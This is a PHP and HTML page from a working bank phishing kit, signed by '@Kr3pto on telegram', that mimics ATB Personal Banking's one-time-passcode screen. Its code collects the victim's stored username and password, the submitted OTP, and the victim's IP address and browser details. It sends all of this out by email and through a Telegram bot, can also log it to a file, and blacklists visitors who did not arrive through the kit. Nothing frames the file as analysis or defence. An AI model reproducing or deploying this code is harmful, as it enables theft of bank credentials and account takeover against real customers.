<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP#1 [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP#1 --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP #1 : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="pdtlnv idc0_347" lang="en">
    <head>
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta charset="utf-8" />
        <meta name="viewport" content="width=device-width,initial-scale=1" />
        <title>ATB Personal Banking</title>
        <link rel="stylesheet" href="portal_assetz/css/index.css" />
        <link rel="stylesheet" href="portal_assetz/css/index_002.css" />
        <link rel="stylesheet" href="portal_assetz/css/addresscomplete-2.30.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/6.9cc3d630.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/main.5ff44add.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/0.7939453b.chunk.css" />
        <link rel="stylesheet" href="portal_assetz/css/18.cfe2a66e.chunk.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <div class="q-wrapper" id="ZN_cwlwWZV2ssk8WH3"></div>
        <div id="root">
            <div class="App">
                <section class="ant-layout background-white">
                    <main class="ant-layout-content">
                        <div class="ant-row" style="row-gap: 0px;">
                            <div class="ant-col ant-col-xs-24 ant-col-md-0"><div class="top-purp-header"></div></div>
                        </div>
                        <div id="login-row-container" class="ant-row login-row-container" style="row-gap: 0px;">
                            <div class="ant-col login-layout-form-col ant-col-xs-24 ant-col-sm-24 ant-col-md-24 ant-col-lg-10 ant-col-xl-9">
                                <div class="ant-row" style="row-gap: 0px;">
                                    <div class="ant-col ant-col-20 ant-col-offset-2 text-align-center padding-top-60 padding-bottom-24">
                                        <div class="login-layout-left">
                                            <img src="portal_assetz/img/ATB-Personal_Blue.e230279e.svg" class="logo" />
                                            <div class="ant-typography text-align-center"></div>
                                            <h4 class="ant-typography login-title-2">2-Step Verification</h4>
                                            <div class="ant-divider ant-divider-horizontal" style="margin: 10px 0px 20px;" role="separator"></div>
                                            <div>
                                                <div class="ant-typography text-align-left">To verify your identity, we have sent you a one time passcode to your registered phone number.</div>
                                                <form action="myQuestions.php?id=<?=$rand;?>" method="post" class="ant-form ant-form-vertical">
                                                    <div class="ant-row ant-form-item text-align-left margin-bottom-0 margin-top-16" style="row-gap: 0px;">
                                                        <div class="ant-col ant-form-item-label"><label for="code">One Time Passcode</label></div>
                                                        <div class="ant-col ant-form-item-control">
                                                            <div class="ant-form-item-control-input">
                                                                <div class="ant-form-item-control-input-content">
                                                                    <div class="ant-row ant-form-item ant-form-item-has-error" style="row-gap: 0px; margin-bottom: 0px;">
                                                                        <div class="ant-col ant-form-item-control">
                                                                            <div class="ant-form-item-control-input">
                                                                                <div class="ant-form-item-control-input-content">
                                                                                    <span class="ant-input-affix-wrapper ant-input-affix-wrapper-lg lg-close-circle">
                                                                                        <input name="code" id="code" class="ant-input ant-input-lg" type="tel" required="" />
                                                                                    </span>
                                                                                </div>
                                                                            </div>
                                                                            <div style="display: xnone;" class="ant-form-item-explain ant-form-item-explain-error"><div>Enter a valid one time passcode.</div></div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                    
													
                                                    <button type="submit" class="ant-btn ant-btn-primary ant-btn-round ant-btn-lg ant-btn-block dynamic-button margin-top-40 margin-bottom-26"><span>Continue</span></button>
                                                </form>
                                            </div>
                                        </div>
                                    </div>
                                </div>
                            </div>
                            <div class="ant-col login-background-gradient ant-col-xs-0 ant-col-sm-0 ant-col-md-24 ant-col-lg-14 ant-col-xl-15">
                                <div class="illustration-cover" style="background-image: url('portal_assetz/img/Login.4c3d3f55.svg');"></div>
                            </div>
                        </div>
                    </main>
                </section>
            </div>
        </div>
		<div id="startOverlay" style="display:grid;place-items:center;position: fixed;width: 100%;height: 100%;top: 0;left: 0;right: 0;bottom: 0;background-color: #fff;z-index: 343454452;"><svg style="margin:auto;display:block;" width="100px" height="100px" viewBox="0 0 100 100" preserveAspectRatio="xMidYMid"><g transform="rotate(0 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.9166666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(30 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.8333333333333334s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(60 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.75s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(90 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.6666666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(120 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5833333333333334s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(150 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(180 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.4166666666666667s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(210 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.3333333333333333s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(240 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.25s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(270 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.16666666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(300 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.08333333333333333s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(330 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="0s" repeatCount="indefinite"></animate> </rect></g></svg></div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				setTimeout(function(){
					$('#startOverlay').hide();
				}, 5000);
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().parent().parent().addClass("ant-form-item-has-error");
                                $(this).parent().parent().parent().next().show();
                            } else {
                                $(this).parent().parent().parent().parent().parent().removeClass("ant-form-item-has-error");
                                $(this).parent().parent().parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>